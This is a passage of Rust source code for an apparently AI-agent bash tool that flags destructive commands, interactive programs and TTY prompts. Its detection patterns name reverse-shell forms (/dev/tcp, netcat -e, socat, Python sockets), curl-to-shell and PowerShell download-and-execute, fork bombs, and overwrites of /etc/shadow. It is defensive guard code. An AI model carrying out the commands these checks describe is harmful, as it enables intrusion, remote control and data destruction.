/// substring-based classifier below (`sleep 1 # kill the cache` must NOT read as a `kill -9`).
/// Quote-aware and word-boundary-aware: a `#` only starts a comment when UNQUOTED and at the start
/// of a word (preceded by whitespace / start-of-input / a shell metachar), matching bash. (Quoted
/// occurrences like `echo 'kill -9'` are NOT stripped — that would need full AST parsing.)
pub fn strip_bash_comments(cmd: &str) -> String {
    let mut out = String::with_capacity(cmd.len());
    let mut quote: Option<char> = None;
    let mut prev_is_boundary = true; // start-of-input is a word boundary
    let mut chars = cmd.chars();
    while let Some(c) = chars.next() {
        if let Some(q) = quote {
            out.push(c);
            // In double quotes (not single), backslash escapes the next char — including `"`, which
            // therefore does NOT close the string. Emit both verbatim so an escaped quote can't
            // desync our quote tracking and make later text look "unquoted" (over-stripping a real
            // command as if it were a comment).
            if q == '"' && c == '\\' {
                if let Some(n) = chars.next() {
                    out.push(n);
                }
                prev_is_boundary = false;
                continue;
            }
            if c == q {
                quote = None;
            }
            prev_is_boundary = false;
            continue;
        }
        match c {
            '\\' => {
                // Unquoted backslash escapes the next char: it becomes a literal word character,
                // never a metacharacter (`;`, `&`, `|`) or a comment introducer (`#`). Emit both
                // verbatim and treat the pair as a non-boundary, so `\;#…` / `\#` don't trigger a
                // spurious comment strip that would delete a following real command.
                out.push(c);
                if let Some(n) = chars.next() {
                    out.push(n);
                }
                prev_is_boundary = false;
            }
            '\'' | '"' => {
                out.push(c);
                quote = Some(c);
                prev_is_boundary = false;
            }
            '#' if prev_is_boundary => {
                // Comment runs to end of line; keep the newline so multi-line commands survive.
                for n in chars.by_ref() {
                    if n == '\n' {
                        out.push('\n');
                        break;
                    }
                }
                prev_is_boundary = true;
            }
            _ => {
                out.push(c);
                prev_is_boundary = c.is_whitespace() || matches!(c, ';' | '&' | '|' | '(');
            }
        }
    }
    out
}

/// The "Always allow" grant key for a bash command: comments stripped + whitespace collapsed, so a
/// cosmetic re-emit of the SAME command (a changed trailing `# comment`, extra spaces) keeps the
/// grant instead of re-prompting. Stays PER-COMMAND (not a `rm *` family prefix): every bash
/// approval is for a destructive command, so a family prefix would over-approve.
pub fn normalize_command_for_grant(command: &str) -> String {
    strip_bash_comments(command)
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

/// Faithful, condensed port of the production `check_destructive_command`: it
/// normalizes simple quoting, strips wrappers, and recurses into subshells / eval /
/// compound parts / pipe-to-shell so a destructive command cannot hide one layer down.
pub fn check_destructive_command(command: &str) -> Option<String> {
    // Strip comments first — the classifier is substring-based, so a `# rm -rf everything` note
    // would otherwise read as a destructive command.
    let command = strip_bash_comments(command);
    let command = command.as_str();
    let cmd = command.to_lowercase();

    fn base(token: &str) -> &str {
        token.rsplit('/').next().unwrap_or(token)
    }
    fn normalize(token: &str) -> String {
        token
            .chars()
            .filter(|c| !matches!(c, '\'' | '"' | '\\'))
            .collect()
    }
    fn uses_expansion(token: &str) -> bool {
        token.contains('$') || token.contains('`')
    }
    fn rm_flags(cmd: &str) -> (bool, bool) {
        let (mut rec, mut force) = (false, false);
        for tok in cmd.split_whitespace().skip(1) {
            if !tok.starts_with('-') {
                break;
            }
            let fc: Vec<char> = tok.chars().skip(1).collect();
            rec |= fc.contains(&'r') || fc.contains(&'R');
            force |= fc.contains(&'f') || fc.contains(&'F');
        }
        (rec, force)
    }
    fn is_artifact_target(token: &str) -> bool {
        let t = token.trim_matches(|c: char| c == '"' || c == '\'' || c == ';');
        if t.is_empty() || t.starts_with('-') {
            return false;
        }
        let last = t.trim_end_matches('/').rsplit('/').next().unwrap_or(t);
        matches!(
            last,
            "node_modules" | "dist" | "build" | ".cache" | "target" | "__pycache__" | ".tmp"
        )
    }
    fn is_artifact_cleanup(cmd: &str) -> bool {
        let mut saw = false;
        for tok in cmd.split_whitespace().skip(1) {
            if tok.starts_with('-') {
                continue;
            }
            saw = true;
            if !is_artifact_target(tok) {
                return false;
            }
        }
        saw
    }
    fn first_matches(cmd: &str, targets: &[&str]) -> bool {
        cmd.split_whitespace()
            .next()
            .map(|f| targets.contains(&base(&normalize(f))))
            .unwrap_or(false)
    }
    fn extract_script(cmd: &str, shell: &str) -> Option<String> {
        for pat in [
            format!("{shell} -c "),
            format!("{shell} -lc "),
            format!("/{shell} -c "),
            format!("/{shell} -lc "),
        ] {
            if let Some(pos) = cmd.find(&pat) {
                let after = &cmd[pos + pat.len()..];
                let script = if after.starts_with('"') || after.starts_with('\'') {
                    let q = after.chars().next()?;
                    match after[1..].find(q) {
                        Some(end) => after[1..end + 1].to_string(),
                        None => after[1..].to_string(),
                    }
                } else {
                    let end = after.find([';', '&', '|', '\n']).unwrap_or(after.len());
                    after[..end].to_string()
                };
                return Some(script);
            }
        }
        None
    }

    // Unwrap leading wrapper commands (timeout/env/nice/strace/…) and re-check, so a
    // wrapped destructive command (`timeout 10 rm -rf /`, `nice rm -rf ~`) cannot evade
    // the first-token checks below.
    fn strip_wrappers(cmd: &str) -> String {
        const WRAPPERS: &[&str] = &[
            "env", "nice", "nohup", "timeout", "strace", "ionice", "taskset", "setsid", "screen",
            "tmux", "script", "unshare", "nsenter", "chroot", "setarch", "linux32", "linux64",
        ];
        const KNOWN: &[&str] = &[
            "rm", "dd", "chmod", "chown", "chgrp", "mkfs", "format", "drop", "python", "perl",
            "ruby", "php", "node",
        ];
        fn b(t: &str) -> &str {
            t.rsplit('/').next().unwrap_or(t)
        }
        let toks: Vec<&str> = cmd.split_whitespace().collect();
        if toks.is_empty() || !WRAPPERS.contains(&b(toks[0])) {
            return cmd.to_string();
        }
        let mut skip = 1;
        while skip < toks.len() {
            let t = toks[skip];
            // Skip the wrapper's flags / values / env-assignments; stop at a real command
            // (a known destructive one, or a path-qualified token).
            if !t.starts_with('-')
                && !t.contains('=')
                && t != "sudo"
                && !WRAPPERS.contains(&b(t))
                && (KNOWN.contains(&b(t)) || t.starts_with('/'))
            {
                break;
            }
            skip += 1;
        }
        if skip < toks.len() {
            toks[skip..].join(" ")
        } else {
            String::new()
        }
    }
    let stripped = strip_wrappers(&cmd);
    if stripped != cmd && !stripped.is_empty() {
        if let Some(r) = check_destructive_command(&stripped) {
            return Some(r);
        }
    }

    // Privilege escalation.
    for tool in [
        "sudo",
        "doas",
        "pkexec",
        "run0",
        "dzdo",
        "pfexec",
        "systemd-run",
        "runuser",
        "su",
        "machinectl",
    ] {
        if cmd.split_whitespace().any(|t| base(t) == tool) {
            return Some(format!("privilege escalation via {tool}"));
        }
    }
    // find -delete / -exec rm.
    if first_matches(&cmd, &["find"]) {
        if cmd.contains("-delete") {
            return Some("find -delete".to_string());
        }
        if cmd.contains("-exec")
            && cmd
                .split("-exec")
                .nth(1)
                .map(|a| a.contains("rm"))
                .unwrap_or(false)
        {
            return Some("find -exec rm".to_string());
        }
    }
    // xargs / parallel running a destructive command — `rm`, or a bulk working-tree revert
    // (`git ls-files -m | xargs git checkout` / `git restore` discards EVERY modified file).
    if (cmd.contains("xargs") || first_matches(&cmd, &["parallel"]))
        && (cmd.contains("rm") || cmd.contains("git checkout") || cmd.contains("git restore"))
    {
        return Some("destructive command via xargs/parallel".to_string());
    }
    // Subshell recursion: `<shell> -c "..."`.
    for shell in [
        "bash", "sh", "zsh", "dash", "ash", "ksh", "python", "python3", "perl", "ruby", "node",
    ] {
        if cmd.contains(&format!("{shell} -c")) || cmd.contains(&format!("{shell} -lc")) {
            if let Some(script) = extract_script(&cmd, shell) {
                if let Some(r) = check_destructive_command(&script) {
                    return Some(format!("destructive in subshell ({shell} -c): {r}"));
                }
            }
        }
    }
    // eval recursion.
    if let Some(rest) = cmd.strip_prefix("eval ") {
        if let Some(r) = check_destructive_command(rest.trim()) {
            return Some(format!("destructive via eval: {r}"));
        }
    }
    // Compound parts: ; && || | — recurse each non-trivial part.
    for sep in [";", "&&", "||", "|"] {
        if cmd.contains(sep) {
            for part in cmd.split(sep) {
                let t = part.trim();
                if t.is_empty() || t.split_whitespace().count() == 1 {
                    continue;
                }
                if let Some(r) = check_destructive_command(t) {
                    return Some(r);
                }
            }
        }
    }
    // Remote script piped to a shell (curl … | sh).
    let downloader = ["curl", "wget", "aria2c", "lynx", "wget2"]
        .iter()
        .any(|&d| cmd.split_whitespace().any(|t| base(t) == d));
    let pipes_to_shell = ["sh", "bash", "zsh", "dash", "ash", "ksh"]
        .iter()
        .any(|&s| cmd.contains(&format!("| {s}")));
    if downloader && pipes_to_shell {
        return Some("remote script piped into shell".to_string());
    }
    // Anything piped into a shell: inspect every upstream part directly, and unwrap
    // `echo`/`printf "<destructive>"` whose quoted payload becomes the shell's input
    // (e.g. `echo 'rm -rf /' | bash`).
    if cmd.contains('|') {
        let parts: Vec<&str> = cmd.split('|').collect();
        for (i, part) in parts.iter().enumerate() {
            let fb = base(part.split_whitespace().next().unwrap_or(""));
            if ["sh", "bash", "zsh", "dash", "ash", "ksh"].contains(&fb) {
                for prev in &parts[..i] {
                    let p = prev.trim();
                    if let Some(r) = check_destructive_command(p) {
                        return Some(format!("destructive command piped to shell: {r}"));
                    }
                    if p.starts_with("echo ") || p.starts_with("printf ") {
                        let payload: String =
                            p.split_whitespace().skip(1).collect::<Vec<_>>().join(" ");
                        let inner = payload.trim_matches(|c| c == '"' || c == '\'');
                        if let Some(r) = check_destructive_command(inner) {
                            return Some(format!(
                                "destructive command piped to shell (via echo/printf): {r}"
                            ));
                        }
                    }
                }
            }
        }
    }
    // Reverse-shell / raw-socket redirect (bash /dev/tcp, /dev/udp).
    if cmd.contains("/dev/tcp/") || cmd.contains("/dev/udp/") {
        return Some("reverse shell / raw socket redirect (/dev/tcp|udp)".to_string());
    }
    // Remote script via process substitution: `sh <(curl …)`. The downloader is often
    // glued to `<(`, so match it as a substring here (not a clean whitespace token).
    if ["curl", "wget", "aria2c", "lynx", "wget2"]
        .iter()
        .any(|d| cmd.contains(d))
        && ["sh <(", "bash <(", "zsh <(", "dash <(", "ash <(", "ksh <("]
            .iter()
            .any(|p| cmd.contains(p))
    {
        return Some("remote script via process substitution".to_string());
    }
    // netcat / ncat listener or -e/-c exec (reverse shell).
    if cmd.split_whitespace().any(|t| {
        [
            "nc",
            "ncat",
            "netcat",
            "nc.openbsd",
            "nc.traditional",
            "pwncat",
        ]
        .contains(&base(t))
    }) && (cmd.contains(" -e")
        || cmd.contains(" -c ")
        || cmd.contains("--exec")
        || cmd.contains("--sh-exec")
        || cmd.contains(" -l")
        || cmd.contains("--listen"))
    {
        return Some("netcat reverse shell / listener".to_string());
    }
    // socat exec / listener tunnels.
    if cmd.split_whitespace().any(|t| base(t) == "socat")
        && (cmd.contains("exec:")
            || cmd.contains("system:")
            || cmd.contains("tcp-listen")
            || cmd.contains("tcp-connect")
            || cmd.contains("udp-listen")
            || cmd.contains("udp-connect")
            || cmd.contains(",pty"))
    {
        return Some("socat reverse shell / tunnel".to_string());
    }
    // Script-language reverse-shell signatures (python/perl/ruby/php sockets + exec).
    if (cmd.contains("import socket")
        || cmd.contains("socket.socket")
        || cmd.contains("tcpsocket")
        || cmd.contains("fsockopen")
        || cmd.contains("io.popen"))
        && (cmd.contains("/bin/sh")
            || cmd.contains("/bin/bash")
            || cmd.contains("subprocess")
            || cmd.contains("exec")
            || cmd.contains("spawn"))
    {
        return Some("script-based reverse shell".to_string());
    }

    // rm with recursive flags (excluding pure build-artifact cleanup); dynamic rm.
    let first = cmd.split_whitespace().next().unwrap_or("");
    let normalized_first = normalize(first);
    let first_base = base(&normalized_first);
    if uses_expansion(first) {
        let (rec, force) = rm_flags(&cmd);
        if rec && !is_artifact_cleanup(&cmd) {
            return Some(format!(
                "dynamic command with recursive{} delete flags",
                if force { " force" } else { "" }
            ));
        }
    }
    if ["rm", "/rm", "/bin/rm", "/usr/bin/rm"].contains(&first_base) {
        let (rec, force) = rm_flags(&cmd);
        if rec && !is_artifact_cleanup(&cmd) {
            return Some(format!(
                "recursive{} delete",
                if force { " force" } else { "" }
            ));
        }
    }
    // dd raw disk write. Gate the `if=/dev/` substring on dd actually being the command
    // so `cd if=/dev/foo` (normalizes to `cdif=/dev/foo`) is not a false positive.
    let dd_norm: String = cmd.split_whitespace().collect();
    if dd_norm.starts_with("ddif=") || (first_base == "dd" && dd_norm.contains("if=/dev/")) {
        return Some("raw disk write (dd)".to_string());
    }
    // Fork bomb.
    if cmd.contains(":(){") || cmd.contains(": (){") || cmd.contains("(){ :|:&") {
        return Some("fork bomb".to_string());
    }
    // Critical system-file overwrite.
    for f in ["/etc/passwd", "/etc/shadow", "/etc/hosts", "/etc/sudoers"] {
        if cmd.contains(&format!("> {f}")) || cmd.contains(&format!(">> {f}")) {
            return Some("critical system file overwrite".to_string());
        }
    }
    // mkfifo / mknod.
    if cmd.contains("mkfifo ") || cmd.contains("mknod ") {
        return Some("named pipe / device node creation".to_string());
    }
    // ORM / migration schema reset (drops all tables; no rm/drop on the command line).
    {
        let toks: Vec<&str> = cmd.split_whitespace().collect();
        let reset_verbs = ["fresh", "refresh", "reset"];
        let triggers = ["--", "migrate", "migration", "db", "database"];
        for w in toks.windows(2) {
            let prev = w[0].trim_matches(|c: char| c == '"' || c == '\'' || c == ';');
            let cur = w[1].trim_matches(|c: char| c == '"' || c == '\'' || c == ';');
            if reset_verbs.contains(&cur) && triggers.contains(&prev) {
                return Some("schema reset (drops all tables)".to_string());
            }
        }
        for t in &toks {
            let t = t.trim_matches(|c: char| c == '"' || c == '\'' || c == ';');
            if let Some((l, r)) = t.split_once(':') {
                if matches!(l, "migrate" | "migration" | "db" | "database")
                    && reset_verbs.contains(&r)
                {
                    return Some("schema reset (drops all tables)".to_string());
                }
            }
        }
    }
    // Windows (cmd.exe / PowerShell) destructive patterns (cmd is already lowercased).
    if cmd.contains("powershell") || cmd.contains("pwsh") {
        if [
            "remove-item",
            "remove-itemproperty",
            "clear-content",
            "set-content",
            "add-content",
            "out-file",
            "new-item",
            "copy-item",
            "move-item",
            "rename-item",
            "set-item",
            "set-itemproperty",
            "format-volume",
            "remove-partition",
            "stop-computer",
            "restart-computer",
        ]
        .iter()
        .any(|command| cmd.contains(command))
        {
            return Some("mutating PowerShell command".to_string());
        }
        let web_dl = [
            "invoke-webrequest",
            "downloadstring",
            "downloadfile",
            "net.webclient",
            "iwr ",
        ]
        .iter()
        .any(|p| cmd.contains(p));
        if web_dl && (cmd.contains("iex") || cmd.contains("invoke-expression")) {
            return Some("PowerShell download-and-execute".to_string());
        }
        if cmd.contains("net.sockets.tcpclient") {
            return Some("PowerShell TCPClient reverse shell".to_string());
        }
    }
    if cmd.contains("netsh ") && cmd.contains("portproxy") {
        return Some("netsh port forwarding".to_string());
    }
    for (pat, reason) in [
        ("runas ", "privilege elevation (runas)"),
        ("takeown ", "ownership change (takeown)"),
        ("icacls ", "ACL change (icacls)"),
        ("diskpart", "disk partition operation (diskpart)"),
        ("rmdir /s", "recursive directory removal (rmdir /s)"),
        ("rd /s", "recursive directory removal (rd /s)"),
        ("del /s", "recursive delete (del /s)"),
    ] {
        if cmd.contains(pat) {
            return Some(reason.to_string());
        }
    }

    // Case-sensitive git short flag (must inspect the ORIGINAL command).
    if command.contains("git branch -D") {
        return Some("force delete branch (git branch -D)".to_string());
    }
    // Working-tree-discarding git — the reported data-loss footgun. Single owner for
    // checkout/switch/restore/reset --hard/clean (tokenized → space-robust); the substring table
    // below keeps only the NON-worktree-discard git cases (force push, history rewrite, …).
    if let Some(reason) = git_worktree_discard(&cmd) {
        return Some(reason.to_string());
    }
    // Substring pattern table (matched against the lowercased command).
    let patterns: &[(&str, &str)] = &[
        ("rmdir ", "directory removal"),
        ("drop table", "SQL DROP TABLE"),
        ("drop database", "SQL DROP DATABASE"),
        ("format ", "disk format"),
        ("mkfs", "filesystem creation"),
        ("chmod 777", "world-writable permission"),
        ("chmod -r ", "recursive permission change"),
        ("chown ", "file ownership change"),
        ("chgrp ", "file group change"),
        ("kill -9", "force kill"),
        ("killall ", "kill all matching processes"),
        ("git push --force", "force push"),
        ("git push -f", "force push"),
        // NOTE: worktree-discard git (reset --hard / clean -f / checkout|switch force+pathspec /
        // restore) is owned by `git_worktree_discard` above (tokenized, space-robust) — do not
        // re-add it here.
        ("--no-verify", "bypassing git hooks"),
        ("git filter-branch", "git history rewrite"),
        ("git filter-repo", "git history rewrite"),
        ("git rebase -i", "interactive rebase"),
        ("git rebase --interactive", "interactive rebase"),
        ("git branch --delete --force", "force delete branch"),
    ];
    for (pat, reason) in patterns {
        if cmd.contains(pat) {
            return Some((*reason).to_string());
        }
    }
    None
}

/// Pre-flight static check for commands that inherently require an interactive terminal / TTY,
/// such as full-screen text editors, process monitors, interactive git prompts, or bare REPLs.
/// Returns `Some(reason)` explaining why the command was blocked, or `None` if execution may proceed.
pub fn check_interactive_command(command: &str) -> Option<String> {
    let command_clean = strip_bash_comments(command);
    let trimmed = command_clean.trim();
    if trimmed.is_empty() {
        return None;
    }

    // If input is piped or redirected from stdin, commands like `cat code.py | python`
    // or `python < code.py` do NOT wait for keyboard input.
    let has_stdin_redirection = trimmed.contains('|') || trimmed.contains('<');

    let inspect_inv = |bin: &str, args: &[String]| -> Option<String> {
        // 1. Interactive full-screen text editors
        if matches!(
            bin,
            "vim" | "vi" | "nvim" | "nano" | "emacs" | "pico" | "joe" | "ed"
        ) {
            return Some(format!(
                "bash: interactive text editor '{bin}' cannot run in non-interactive agent environment. Use dedicated file tools ('read', 'write', 'edit') instead."
            ));
        }

        // 2. Interactive terminal monitors
        if matches!(bin, "htop" | "btop" | "atop" | "glances" | "nmon") {
            return Some(format!(
                "bash: interactive monitor '{bin}' requires a TTY and will hang. Use non-interactive alternatives like 'ps aux' or 'top -b -n 1' instead."
            ));
        }
        if bin == "top" {
            let has_batch_mode = args.iter().any(|a| {
                let w = arg_word(a);
                w == "-b" || (w.starts_with('-') && !w.starts_with("--") && w.contains('b'))
            });
            if !has_batch_mode {
                return Some(
                    "bash: 'top' without batch mode requires a TTY and will hang. Use 'top -b -n 1' or 'ps aux' instead.".to_string(),
                );
            }
        }

        // 3. Git interactive prompts. Flag meaning is subcommand-specific:
        // `git log -p` / `git show -p` dump patches; `git log -i` is ignore-case.
        // Only hunk-picking / interactive-add / rebase -i need a TTY.
        if bin == "git" && git_args_are_interactive(args) {
            return Some(
                "bash: interactive git flag (-p/--patch/-i/--interactive) requires a TTY and cannot run. Use non-interactive git commands instead.".to_string(),
            );
        }

        // 4. Bare REPLs (only when stdin is not redirected/piped)
        if !has_stdin_redirection {
            let non_flags = non_flag_words(args);
            let has_eval_flag = args.iter().any(|a| {
                let w = arg_word(a);
                matches!(
                    w,
                    "-c" | "-e" | "-m" | "--version" | "-v" | "-V" | "--help" | "-h"
                )
            });

            if matches!(bin, "python" | "python3" | "py" | "pythonw") {
                if non_flags.is_empty() && !has_eval_flag {
                    return Some(format!(
                        "bash: interactive REPL '{bin}' detected without script arguments. Run '{bin} -c \"...\"' or pass a script file instead."
                    ));
                }
            } else if matches!(bin, "node" | "nodejs" | "deno" | "bun") {
                if non_flags.is_empty() && !has_eval_flag {
                    return Some(format!(
                        "bash: interactive REPL '{bin}' detected without script arguments. Run '{bin} -e \"...\"' or pass a script file instead."
                    ));
                }
            } else if matches!(bin, "sqlite3" | "psql" | "mysql" | "redis-cli" | "mongosh") {
                if non_flags.is_empty() && !has_eval_flag {
                    return Some(format!(
                        "bash: interactive database shell '{bin}' detected without query or script argument. Pass a query string or script file."
                    ));
                }
            }
        }

        None
    };

    if let Some(invs) = bash_invocations(trimmed) {
        for inv in invs {
            let bin = command_basename(&inv.command);
            if let Some(reason) = inspect_inv(&bin, &inv.arguments) {
                return Some(reason);
            }
        }
    } else {
        // Fallback for commands where tree-sitter cannot parse the whole tree
        // (e.g. complex multiline inline scripts, Windows backslash paths, unclosed quotes).
        // Tokenize command segments and extract REAL arguments instead of passing empty &[]!
        for (bin, args) in fallback_command_invocations(trimmed) {
            if let Some(reason) = inspect_inv(&bin, &args) {
                return Some(reason);
            }
        }
    }

    None
}

/// Robust shell segmenter that parses command invocations and arguments even when
/// tree-sitter fails to produce a clean AST on complex scripts or Windows constructs.
fn fallback_command_invocations(source: &str) -> Vec<(String, Vec<String>)> {
    let mut segments = Vec::new();
    let mut cur = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    for c in source.chars() {
        if escaped {
            cur.push(c);
            escaped = false;
            continue;
        }
        if c == '\\' && !in_single {
            escaped = true;
            cur.push(c);
            continue;
        }
        if c == '\'' && !in_double {
            in_single = !in_single;
            cur.push(c);
            continue;
        }
        if c == '"' && !in_single {
            in_double = !in_double;
            cur.push(c);
            continue;
        }
        if !in_single && !in_double && matches!(c, ';' | '&' | '|' | '\n' | '\r') {
            if !cur.trim().is_empty() {
                segments.push(std::mem::take(&mut cur));
            }
            continue;
        }
        cur.push(c);
    }
    if !cur.trim().is_empty() {
        segments.push(cur);
    }

    let mut invocations = Vec::new();
    for seg in segments {
        let tokens = split_shell_tokens(&seg);
        if tokens.is_empty() {
            continue;
        }
        let mut cmd = None;
        let mut args = Vec::new();
        for tok in tokens {
            // Skip variable assignments prefix (e.g. `VAR=1 cmd`)
            if cmd.is_none() && is_env_var_assign(&tok) {
                continue;
            }
            if cmd.is_none() {
                cmd = Some(command_basename(&tok));
            } else {
                args.push(tok);
            }
        }
        if let Some(c) = cmd {
            invocations.push((c, args));
        }
    }
    invocations
}

fn split_shell_tokens(seg: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut cur = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    for c in seg.chars() {
        if escaped {
            cur.push(c);
            escaped = false;
            continue;
        }
        if c == '\\' && !in_single {
            escaped = true;
            cur.push(c);
            continue;
        }
        if c == '\'' && !in_double {
            in_single = !in_single;
            cur.push(c);
            continue;
        }
        if c == '"' && !in_single {
            in_double = !in_double;
            cur.push(c);
            continue;
        }
        if !in_single && !in_double && c.is_whitespace() {
            if !cur.is_empty() {
                tokens.push(std::mem::take(&mut cur));
            }
            continue;
        }
        cur.push(c);
    }
    if !cur.is_empty() {
        tokens.push(cur);
    }
    tokens
}

fn is_env_var_assign(tok: &str) -> bool {
    if let Some(eq_pos) = tok.find('=') {
        if eq_pos > 0 {
            let name = &tok[..eq_pos];
            return name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                && name.chars().next().map_or(false, |c| !c.is_ascii_digit());
        }
    }
    false
}

/// Strip ANSI escape sequences (CSI sequences like `\x1b[...m`, OSC, etc.) from a string
/// so that colored prompts or logs can be inspected reliably across platforms.
pub(crate) fn strip_ansi_codes(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut chars = input.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\x1b' {
            if let Some(&next) = chars.peek() {
                if next == '[' {
                    chars.next(); // consume '['
                                  // Consume until terminating character (typically ascii letter or '~')
                    while let Some(&ch) = chars.peek() {
                        chars.next();
                        if ch.is_ascii_alphabetic() || ch == '~' {
                            break;
                        }
                    }
                    continue;
                } else if next == ']' {
                    chars.next(); // consume ']' (OSC sequence)
                                  // Consume until BEL (\x07) or ST (\x1b\)
                    while let Some(&ch) = chars.peek() {
                        chars.next();
                        if ch == '\x07' {
                            break;
                        }
                        if ch == '\x1b' && chars.peek() == Some(&'\\') {
                            chars.next();
                            break;
                        }
                    }
                    continue;
                }
            }
        }
        out.push(c);
    }
    out
}

#[derive(Debug, PartialEq, Eq, Clone, Copy)]
pub(crate) enum InteractiveFingerprint {
    /// Full screen TUI such as vim, nano, less (alternate screen buffer escape sequence).
    FullScreenTui,
    /// Unfinished trailing prompt waiting for keyboard input, such as `[y/N]` or `Password:` without a trailing newline.
    TrailingPrompt(&'static str),
}

/// Inspects captured stdout/stderr bytes for signatures of an interactive TUI
/// (such as alternate screen buffer sequences used by vim/nano/less) or an interactive
/// prompt actively waiting on keyboard input (e.g. unterminated "[y/N]" or "Password:").
///
/// Crucially, normal logs ending with a newline (`\n` or `\r\n`) are NEVER classified as a `TrailingPrompt`.
pub(crate) fn detect_interactive_prompt_or_tui(
    out: &[u8],
    err: &[u8],
) -> Option<InteractiveFingerprint> {
    // 1. Alternate Screen Buffer escape sequences (Vim, Nano, Less, Htop, curses)
    const TUI_SEQUENCES: &[&[u8]] = &[b"\x1b[?1049h", b"\x1b[?47h", b"\x1b[?1047h"];
    for seq in TUI_SEQUENCES {
        if out.windows(seq.len()).any(|w| w == *seq) || err.windows(seq.len()).any(|w| w == *seq) {
            return Some(InteractiveFingerprint::FullScreenTui);
        }
    }

    // 2. Check for an unterminated prompt line waiting for keyboard input.
    // In interactive CLIs, a prompt is printed with `print` (NO trailing newline `\n` or `\r\n`),
    // leaving the cursor at the end of the line. A complete log line terminated by `\n` or `\r\n`
    // is never waiting for input on that line.
    let check_unterminated_prompt = |bytes: &[u8]| -> Option<&'static str> {
        if bytes.is_empty() {
            return None;
        }
        let text = String::from_utf8_lossy(bytes);
        let stripped = strip_ansi_codes(&text);
        // If the stream ends with a newline (allowing trailing whitespace after \n or \r), it is a completed log line.
        let trimmed_end = stripped.trim_end_matches([' ', '\t']);
        if trimmed_end.ends_with('\n') || trimmed_end.ends_with('\r') {
            return None;
        }

        // It is an incomplete/unterminated line. Inspect the line's text.
        let last_line = stripped.lines().next_back()?.trim();
        let lower = last_line.to_ascii_lowercase();

        if lower.ends_with("[y/n]")
            || lower.ends_with("[y/n]?")
            || lower.ends_with("[y/n]:")
            || lower.ends_with("(y/n)")
            || lower.ends_with("(y/n)?")
            || lower.ends_with("(yes/no)?")
            || lower.ends_with("(yes/no):")
            || lower.ends_with("press any key to continue . . .")
            || lower.ends_with("press any key to continue...")
            || lower.ends_with("password:")
            || lower.ends_with("enter passphrase:")
            || lower.ends_with(">>>")
        {
            return Some("interactive confirmation / password prompt");
        }
        None
    };

    if let Some(desc) = check_unterminated_prompt(out) {
        return Some(InteractiveFingerprint::TrailingPrompt(desc));
    }
    if let Some(desc) = check_unterminated_prompt(err) {
        return Some(InteractiveFingerprint::TrailingPrompt(desc));
    }

    None
}

/// The strict read-only command allowlist: the FIRST word of every pipeline
/// segment must be one of these for the command to be considered parallel-safe.
/// Deliberately tiny — these commands do not write files, mutate state, or run
/// other programs (with the `find` carve-out handled below). Widening this is a
/// future step, not a v1 concern.
const READ_ONLY_BASH_ALLOWLIST: &[&str] = &[
    "grep", "rg", "cat", "head", "tail", "ls", "find", "wc", "echo", "pwd", "which", "stat", "cut",
    "tr", "nl", "rev", "basename", "dirname", "file", "printf", "true", "false", "seq", "column",
    "cd", // read-only builtin: only changes THIS process's cwd, scoped to this bash call.
];

/// Parse `command` as bash with tree-sitter. `None` on parser-load failure or a
/// completely unparseable input. The caller must still reject trees containing
/// ERROR/MISSING nodes (a partial parse) — see `is_read_only_bash`.
fn parse_bash(command: &str) -> Option<tree_sitter::Tree> {
    use std::cell::RefCell;
    thread_local! {
        static PARSER: RefCell<Option<tree_sitter::Parser>> = RefCell::new(None);
    }
    PARSER.with(|slot| {
        let mut opt = slot.borrow_mut();
        if opt.is_none() {
            let mut p = tree_sitter::Parser::new();
            p.set_language(&tree_sitter_bash::LANGUAGE.into()).ok()?;
            *opt = Some(p);
        }
        opt.as_mut().unwrap().parse(command, None)
    })
}

/// One concrete command invocation extracted from a Bash syntax tree.
///
/// This is intentionally syntax-only: product layers decide whether `cargo test`,
/// `git commit`, or an arbitrary executable is permitted. Returning `None` means the
/// source could not be parsed completely, so policy callers can fail closed.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct BashInvocation {
    pub command: String,
    pub arguments: Vec<String>,
}

/// Parse every command invocation in `source`, including invocations nested in command
/// substitutions and subshells. Quoted separators remain argument data rather than being
/// mistaken for pipelines. The result preserves source order.
pub fn bash_invocations(source: &str) -> Option<Vec<BashInvocation>> {
    let source = source.trim();
    if source.is_empty() {
        return None;
    }
    let tree = parse_bash(source)?;
    let root = tree.root_node();
    if root.has_error() {
        return None;
    }
    let bytes = source.as_bytes();
    let mut nodes = Vec::new();
    let mut stack = vec![root];
    while let Some(node) = stack.pop() {
        if node.kind() == "command" {
            nodes.push(node);
        }
        for index in (0..node.child_count() as u32).rev() {
            stack.push(node.child(index)?);
        }
    }
    nodes.sort_by_key(|node| node.start_byte());

    let mut invocations = Vec::with_capacity(nodes.len());
    for node in nodes {
        let mut command = None;
        let mut arguments = Vec::new();
        for index in 0..node.named_child_count() as u32 {
            let child = node.named_child(index)?;
            let text = child.utf8_text(bytes).ok()?.to_string();
            if child.kind() == "command_name" && command.is_none() {
                command = Some(text);
            } else if matches!(
                child.kind(),
                "word" | "raw_string" | "string" | "concatenation" | "number"
            ) {
                arguments.push(text);
            }
        }
        invocations.push(BashInvocation {
            command: command?,
            arguments,
        });
    }
    Some(invocations)
}

fn command_basename(name: &str) -> String {
    let t = name.trim_matches(|c| c == '"' || c == '\'');
    let t = t.rsplit(['/', '\\']).next().unwrap_or(t);
    let lower = t.to_ascii_lowercase();
    for suffix in [".exe", ".cmd", ".bat", ".ps1"] {
        if let Some(stripped) = lower.strip_suffix(suffix) {
            return stripped.to_string();
        }
    }
    lower
}

fn arg_word(s: &str) -> &str {
    s.trim_matches(|c| c == '"' || c == '\'' || c == '`')
}

/// Git global flags that consume the next argv token before the subcommand.
const GIT_GLOBAL_VALUE_FLAGS: &[&str] = &[
    "-C",
    "-c",
    "--git-dir",
    "--work-tree",
    "--namespace",
    "--exec-path",
    "--config-env",
    "--list-cmds",
    "--attr-source",
];

fn git_invocation_subcommand(args: &[String]) -> Option<&str> {
    let mut i = 0;
    while i < args.len() {
        let w = arg_word(&args[i]);
        if w.starts_with('-') {
            let glued = w.contains('=');
            let takes_value = GIT_GLOBAL_VALUE_FLAGS
                .iter()
